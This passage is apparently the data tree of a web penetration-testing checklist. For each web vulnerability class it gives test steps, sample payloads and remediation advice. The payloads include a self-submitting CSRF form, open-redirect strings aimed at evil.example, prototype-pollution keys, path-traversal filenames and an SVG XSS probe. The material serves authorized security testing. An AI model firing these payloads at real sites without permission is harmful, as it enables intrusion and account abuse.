        summary: "Browser-mediated and proxy/cache attacks targeting users' sessions, redirects, frames, and HTTP parsing."
      },
      children: [
        {
          id: "v-csrf",
          label: "Cross-Site Request Forgery (CSRF)",
          meta: {
            summary:
              "Forces a victim's authenticated browser to send an unwanted state-changing request due to missing anti-CSRF tokens or weak SameSite cookie policy.",
            howTo: [
              "Find state-changing requests authenticated solely by cookies.",
              "Test removing the CSRF token parameter/header, sending an empty token, or reusing another test account's token.",
              "Test changing POST to GET or switching Content-Type (e.g., application/json → text/plain)."
            ],
            codeTitle: "PoC HTML Template (Authorized Test Only)",
            code: [
              "<html><body>",
              "  <form action=\"https://<authorized-target>/<action>\" method=\"POST\">",
              "    <input type=\"hidden\" name=\"<field>\" value=\"<value>\" />",
              "  </form>",
              "  <script>document.forms[0].submit();</script>",
              "</body></html>",
              "",
              "# Bypass checks:",
              "- Omit CSRF token entirely",
              "- Supply CSRF token from another test account",
              "- Change Content-Type to text/plain or application/x-www-form-urlencoded",
              "- Check SameSite attribute on session cookie (None vs Lax/Strict)"
            ].join("\n"),
            remediation:
              "Use unpredictable per-session/per-request synchronizer tokens validated server-side, set SameSite=Lax/Strict, and require custom headers/JSON validation for APIs."
          }
        },
        {
          id: "v-clickjack",
          label: "Clickjacking (UI Redressing)",
          meta: {
            summary:
              "Target page can be framed in a malicious <iframe>, tricking users into clicking hidden buttons or sensitive actions.",
            howTo: [
              "Check response headers for X-Frame-Options and CSP frame-ancestors.",
              "Load the page in a minimal local iframe PoC page to confirm rendering."
            ],
            codeTitle: "PoC Check",
            code: [
              "<iframe src=\"https://<authorized-target>/<page>\" width=\"800\" height=\"600\"></iframe>",
              "",
              "# Expected defense headers:",
              "Content-Security-Policy: frame-ancestors 'none';",
              "X-Frame-Options: DENY"
            ].join("\n"),
            remediation:
              "Set CSP frame-ancestors 'none' (or explicit allowlist) and X-Frame-Options: DENY / SAMEORIGIN."
          }
        },
        {
          id: "v-openredirect",
          label: "Open Redirect",
          meta: {
            summary:
              "Unvalidated redirect URL parameters forward users to external attacker-controlled sites (phishing, OAuth token theft, SSRF chaining).",
            howTo: [
              "Look for parameters controlling post-login, logout, or continue navigation.",
              "Test full external URLs and parser-confusion bypasses."
            ],
            codeTitle: "Payloads",
            code: [
              "https://evil.example",
              "//evil.example",
              "/\\evil.example",
              "////evil.example",
              "https://<target>@evil.example",
              "https://<target>.evil.example",
              "%2f%2fevil.example"
            ].join("\n"),
            remediation:
              "Allow only relative paths starting with a single / (not // or /\\) or validate against a strict host allowlist."
          }
        },
        {
          id: "v-postmessage",
          label: "postMessage Vulnerabilities",
          meta: {
            summary:
              "Cross-window message handlers fail to validate event.origin or send sensitive data with targetOrigin '*'.",
            howTo: [
              "Search JS bundles for addEventListener('message' and .postMessage(.",
              "Verify strict event.origin equality checks (not includes/startsWith) and inspect how event.data is rendered."
            ],
            codeTitle: "Vulnerable Patterns",
            code: [
              "window.addEventListener('message', (e) => { /* missing e.origin check */ innerHTML = e.data; });",
              "targetWindow.postMessage(secret, '*');",
              "if (e.origin.indexOf('trusted.com') !== -1)  // bypass via trusted.com.evil.example"
            ].join("\n"),
            remediation:
              "Always verify e.origin with exact match against an allowlist, specify explicit targetOrigin on send, and avoid unsafe DOM sinks."
          }
        },
        {
          id: "v-cache",
          label: "Web Cache Poisoning / Deception",
          meta: {
            summary:
              "Poisoning unkeyed headers/parameters caches malicious content for other users; Cache Deception tricks caches into storing private user responses.",
            howTo: [
              "Inspect Cache-Control, Age, X-Cache, and Vary headers.",
              "Test unkeyed headers (X-Forwarded-Host, X-Forwarded-Scheme, X-Original-URL) for reflection in cached responses.",
              "For deception, test appending static extensions to dynamic private paths (only with test account)."
            ],
            codeTitle: "Probes",
            code: [
              "X-Forwarded-Host: vapt-check.example",
              "X-Forwarded-Scheme: nothttps",
              "# Static-extension confusion check on authenticated test route:",
              "<private-path>/nonexistent.css",
              "<private-path>%2f..%2fnonexistent.js"
            ].join("\n"),
            remediation:
              "Set Cache-Control: no-store, private on sensitive responses, include all routing inputs in cache keys, and normalize paths identically across CDN and origin."
          }
        },
        {
          id: "v-proto",
          label: "Prototype Pollution",
          meta: {
            summary:
              "Unsafe recursive object merges in JavaScript allow injecting properties onto Object.prototype (client-side XSS/DoS or server-side RCE).",
            howTo: [
              "Test query parsers and JSON merge endpoints with __proto__ and constructor.prototype keys.",
              "In the browser console, check whether harmless marker properties appear on Object.prototype."
            ],
            codeTitle: "Benign Verification Payloads",
            code: [
              "# Query string",
              "?__proto__[vaptPolluted]=yes",
              "?constructor[prototype][vaptPolluted]=yes",
              "",
              "# JSON body",
              "{\"__proto__\": {\"vaptPolluted\": \"yes\"}}",
              "{\"constructor\": {\"prototype\": {\"vaptPolluted\": \"yes\"}}}",
              "",
              "# Browser console check",
              "({}).vaptPolluted === 'yes'"
            ].join("\n"),
            remediation:
              "Block __proto__, constructor, and prototype keys during merges; use Object.create(null) or Map; validate JSON schemas strictly."
          }
        }
      ]
    },
    {
      id: "vuln-logic-api",
      label: "API & Business Logic",
      meta: {
        summary: "Flaws in API schemas, mass assignment, GraphQL, race conditions, and business rule enforcement."
      },
      children: [
        {
          id: "v-mass",
          label: "Mass Assignment",
          meta: {
            summary:
              "APIs bind raw client JSON directly to internal models, letting attackers overwrite hidden fields (role, balance, verified, price, ownerId).",
            howTo: [
              "Compare fields returned in GET responses against fields expected in POST/PUT/PATCH requests.",
              "Inject sensitive read-only properties into update/signup bodies and check if they persist."
            ],
            codeTitle: "Candidate Fields to Test",
            code: [
              "\"role\": \"admin\"",
              "\"isAdmin\": true",
              "\"verified\": true",
              "\"emailVerified\": true",
              "\"balance\": 9999",
              "\"discount\": 100",
              "\"subscription\": \"pro\""
            ].join("\n"),
            remediation:
              "Use explicit allowlisted DTOs / schemas per endpoint and never bind raw request objects directly to ORM models."
          }
        },
        {
          id: "v-excessive-data",
          label: "Excessive Data Exposure",
          meta: {
            summary:
              "API returns full database objects containing sensitive fields (hashes, tokens, internal IDs, other users' PII) while relying on the UI to hide them.",
            howTo: [
              "Inspect raw JSON responses in Burp Proxy rather than only what the frontend renders.",
              "Flag fields like password hashes, tokens, API keys, internal notes, SSN/PII, or debug metadata."
            ],
            codeTitle: "Sensitive Keys to Watch",
            code: [
              "password, passwordHash, secret, apiKey, token, resetToken",
              "internalNotes, ssn, taxId, bankAccount, role, permissions"
            ].join("\n"),
            remediation:
              "Project only required response fields explicitly via response DTOs / serializers."
          }
        },
        {
          id: "v-graphql",
          label: "GraphQL Vulnerabilities",
          meta: {
            summary:
              "Exposed introspection, missing resolver-level authorization, query batching/aliasing abuse, or injection inside GraphQL arguments.",
            howTo: [
              "Send an introspection query to inspect types, queries, and mutations.",
              "Test object-level authorization inside each resolver (swap IDs between test accounts).",
              "Test field suggestions, batching arrays, and alias-based rate-limit bypass."
            ],
            codeTitle: "Introspection & Checks",
            code: [
              "{\"query\":\"{__schema{types{name fields{name}}}}\"}",
              "",
              "# Aliasing check (e.g., testing rate limit handling safely)",
              "query { a: viewer { id } b: viewer { id } }",
              "",
              "# Check missing auth on mutations and nested child object resolvers"
            ].join("\n"),
            remediation:
              "Disable introspection in production if unneeded, enforce auth in every resolver, limit query depth/complexity, and disable unbounded batching."
          }
        },
        {
          id: "v-race",
          label: "Race Conditions (TOCTOU)",
          meta: {
            summary:
              "Concurrent requests hit a check-then-act window before state updates commit, enabling double redemption of single-use coupons, gifts, balances, or limits.",
            howTo: [
              "Identify single-use or quota-limited actions (redeem, withdraw, apply coupon, invite, vote).",
              "Send a small controlled burst of identical parallel requests (e.g., Burp Repeater Send group in parallel) using authorized test accounts only.",
              "Check if the action succeeded more times than permitted."
            ],
            codeTitle: "Test Approach",
            code: [
              "# Single-packet / HTTP/2 parallel burst in Burp Repeater",
              "# Send 5-15 identical requests simultaneously against a single-use test coupon/balance",
              "# Verify final DB/state reflects only 1 execution"
            ].join("\n"),
            remediation:
              "Use database transactions with row-level locking, atomic conditional updates, unique constraints, and idempotency keys."
          }
        },
        {
          id: "v-bizlogic",
          label: "Price, Quantity & Workflow Manipulation",
          meta: {
            summary:
              "Server trusts client-supplied totals, negative quantities, currency mismatches, or out-of-order workflow steps.",
            howTo: [
              "Test negative/zero quantities, fractional amounts, modified totals, and currency codes.",
              "Test applying coupons multiple times or after checkout recalculation.",
              "Attempt jumping directly to final confirmation steps."
            ],
            codeTitle: "Test Values",
            code: [
              "quantity: -1, 0, 0.5, 999999",
              "price: 0, 0.01, -10",
              "discount: 100, 150, -50",
              "currency: switch high-value to low-value currency code"
            ].join("\n"),
            remediation:
              "Always compute prices, taxes, discounts, and inventory checks server-side from authoritative records."
          }
        }
      ]
    },
    {
      id: "vuln-files",
      label: "Files & Deserialization",
      meta: {
        summary: "Flaws in file uploads, archive extraction, and deserializing untrusted payloads."
      },
      children: [
        {
          id: "v-fileupload",
          label: "Unrestricted File Upload",
          meta: {
            summary:
              "Insufficient validation allows uploading dangerous scripts, SVG XSS, polyglots, oversized files, or overwriting files via path traversal filenames.",
            howTo: [
              "Test disallowed extensions, double extensions, uppercase/trailing-dot variants, and MIME mismatches.",
              "Upload a harmless SVG containing an alert probe to test stored XSS if served inline.",
              "Check if uploaded files are served from the same origin with executable or HTML content types."
            ],
            codeTitle: "Safe Verification Checks",
            code: [
              "# Extension / filter variants (benign text content only)",
              "test.php, test.php5, test.phtml, test.php.jpg, test.PhP, test.php%00.jpg",
              "test.svg  (Content-Type: image/svg+xml)",
              "../../test.txt   # path traversal in filename",
              "",
              "# Benign SVG XSS probe",
              "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"></svg>"
            ].join("\n"),
            remediation:
              "Allowlist extensions, verify magic bytes server-side, rename files with random UUIDs, store outside web root or on an isolated cookieless domain with Content-Disposition: attachment and X-Content-Type-Options: nosniff."
          }
        },
        {
          id: "v-deser",
          label: "Insecure Deserialization",
          meta: {
            summary:
              "Untrusted serialized objects are reconstructed directly, potentially triggering gadget chains leading to logic bypass or RCE.",
            howTo: [
              "Spot serialized formats in cookies, tokens, hidden fields, or request bodies (Java, PHP, Python pickle, .NET).",
              "Verify safely by toggling benign object properties or checking type/error behavior without deploying destructive gadgets."
            ],
            codeTitle: "Format Indicators",
            code: [
              "Java:   hex AC ED 00 05  | Base64 rO0AB",
              "PHP:    O:<len>:\"<Class>\":<n>:{...}",
              "Python: pickle opcodes (gASV... Base64)",
              ".NET:   AAEAAAD... / unsigned ViewState"
            ].join("\n"),
            remediation:
              "Avoid deserializing untrusted native objects; prefer strict JSON schemas with explicit types and sign serialized state with HMAC."
          }
        },
        {
          id: "v-zipslip",
          label: "Zip Slip (Archive Traversal)",
          meta: {
            summary:
              "Extracting uploaded archives without validating entry paths allows writing files outside the target directory.",
            howTo: [
              "If archive uploads exist, test a benign archive containing a harmless entry path like ../vapt_test.txt in an authorized test environment."
            ],
            codeTitle: "Archive Entry Check",
            code: [
              "../vapt_test.txt",
              "..\\vapt_test.txt",
              "sub/../../vapt_test.txt"
            ].join("\n"),
            remediation:
              "Resolve canonical destination paths for every archive entry and reject any path escaping the intended extraction root."
          }
        }
      ]
    },
    {
      id: "vuln-infra",
      label: "HTTP & Infrastructure",
      meta: {
        summary: "Protocol-level, DNS, header, and error-handling flaws."
      },
      children: [
        {
          id: "v-smuggling",
          label: "HTTP Request Smuggling",
          meta: {
            summary:
              "Discrepancy between frontend proxy and backend server parsing Content-Length vs Transfer-Encoding allows request smuggling and cache/auth bypasses.",
            howTo: [
              "Test cautiously only when explicitly permitted in scope (can impact shared connections).",
              "Check for CL.TE / TE.CL / H2.CL timing anomalies using benign probe requests."
            ],
            codeTitle: "Headers Involved",
            code: [
              "Content-Length vs Transfer-Encoding: chunked",
              "Obfuscated TE: Transfer-Encoding: xchunked / tab / leading space",
              "HTTP/2 downgrade (H2.CL, H2.TE)"
            ].join("\n"),
            remediation:
              "Use HTTP/2 end-to-end, reject ambiguous requests carrying both CL and TE, and normalize headers at the edge proxy."
          }
        },
        {
          id: "v-hostheader",
          label: "Host Header Injection",
          meta: {
            summary:
              "Server trusts client-supplied Host or X-Forwarded-Host headers to build URLs, cache keys, or route requests.",
            howTo: [
              "Modify Host or add X-Forwarded-Host on redirects, asset links, and password-reset flows (authorized test account).",
              "Verify whether the injected value appears in response headers or generated links."
            ],
            codeTitle: "Header Probes",
            code: [
              "Host: vapt-check.example",
              "X-Forwarded-Host: vapt-check.example",
              "X-Host: vapt-check.example",
              "Forwarded: host=vapt-check.example"
            ].join("\n"),
            remediation:
              "Validate Host strictly against an allowlist of configured domains and avoid using request headers to generate security-sensitive absolute URLs."
          }
        },
        {
          id: "v-subtakeover",
          label: "Subdomain Takeover",
          meta: {
            summary:
              "A dangling DNS CNAME/A record points to an unclaimed third-party cloud service (GitHub Pages, S3, Azure, Heroku, etc.).",
            howTo: [
              "Resolve in-scope subdomains and inspect CNAME records.",
              "Check for vendor 'not found / no such bucket / unclaimed site' error fingerprints.",
              "Do NOT claim the target's subdomain — report the dangling DNS record with evidence."
            ],
            codeTitle: "Common Error Fingerprints",
            code: [
              "AWS S3:        NoSuchBucket",
              "GitHub Pages:  There isn't a GitHub Pages site here",
              "Heroku:        No such app",
              "Azure:         Web app not found / 404"
            ].join("\n"),
            remediation:
              "Remove dangling DNS records immediately when decommissioning cloud resources and use DNS verification."
          }
        },
        {
          id: "v-headers",
          label: "Missing Security Headers",
          meta: {
            summary:
              "Absence of defense-in-depth HTTP headers weakens protection against XSS, clickjacking, MIME sniffing, and downgrade attacks.",
            howTo: [
              "Inspect response headers on main HTML pages and sensitive API endpoints.",
              "Check for weak CSP directives like 'unsafe-inline', 'unsafe-eval', or wildcards (*)."
            ],
            codeTitle: "Recommended Baseline Headers",
            code: [
              "Strict-Transport-Security: max-age=31536000; includeSubDomains",
              "Content-Security-Policy: default-src 'self'; frame-ancestors 'none'",
              "X-Content-Type-Options: nosniff",
              "X-Frame-Options: DENY",
              "Referrer-Policy: strict-origin-when-cross-origin",
              "Permissions-Policy: geolocation=(), camera=(), microphone=()"
            ].join("\n"),
            remediation:
              "Configure baseline security headers centrally at the web server, CDN, or application middleware."
          }
        },
        {
          id: "v-info-disc",
          label: "Information Disclosure & Verbose Errors",
          meta: {
            summary:
              "Leaked stack traces, source maps, environment variables, version banners, or debug pages assist attackers in chaining exploits.",
            howTo: [
              "Inspect HTML comments, JS source maps, error responses, and response headers.",
              "Send unexpected types (array instead of string, malformed JSON) to check error handling."
            ],
            codeTitle: "Probes",
            code: [
              "Malformed JSON: {\"a\":",
              "Wrong type:     {\"id\": [\"test\"]}",
              "Common leaks:   Server, X-Powered-By, .js.map files, stack traces, internal IPs"
            ].join("\n"),
            remediation:
              "Return generic client error messages, disable debug pages and public source maps in production, and log full diagnostics internally."
          }
        }
      ]
    }
  ]
};
